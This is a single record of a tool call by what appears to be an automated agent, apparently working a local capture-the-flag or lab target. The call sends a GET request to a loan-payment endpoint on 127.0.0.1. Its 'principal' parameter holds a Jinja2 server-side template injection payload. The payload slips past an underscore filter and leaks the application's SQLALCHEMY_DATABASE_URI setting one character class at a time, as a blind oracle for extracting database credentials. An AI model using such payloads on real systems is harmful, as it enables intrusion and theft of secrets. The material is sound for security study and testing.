# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; 若输出111149则有4个未知字符，需继续提取","directly_call_identifier":"unknown_char_count_oracle","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","keyword":"loan_principal","method":"GET","query-params":"principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%for c in val%}{%if c in 'sABCDEHILMQRSTUY%'%}{%else%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

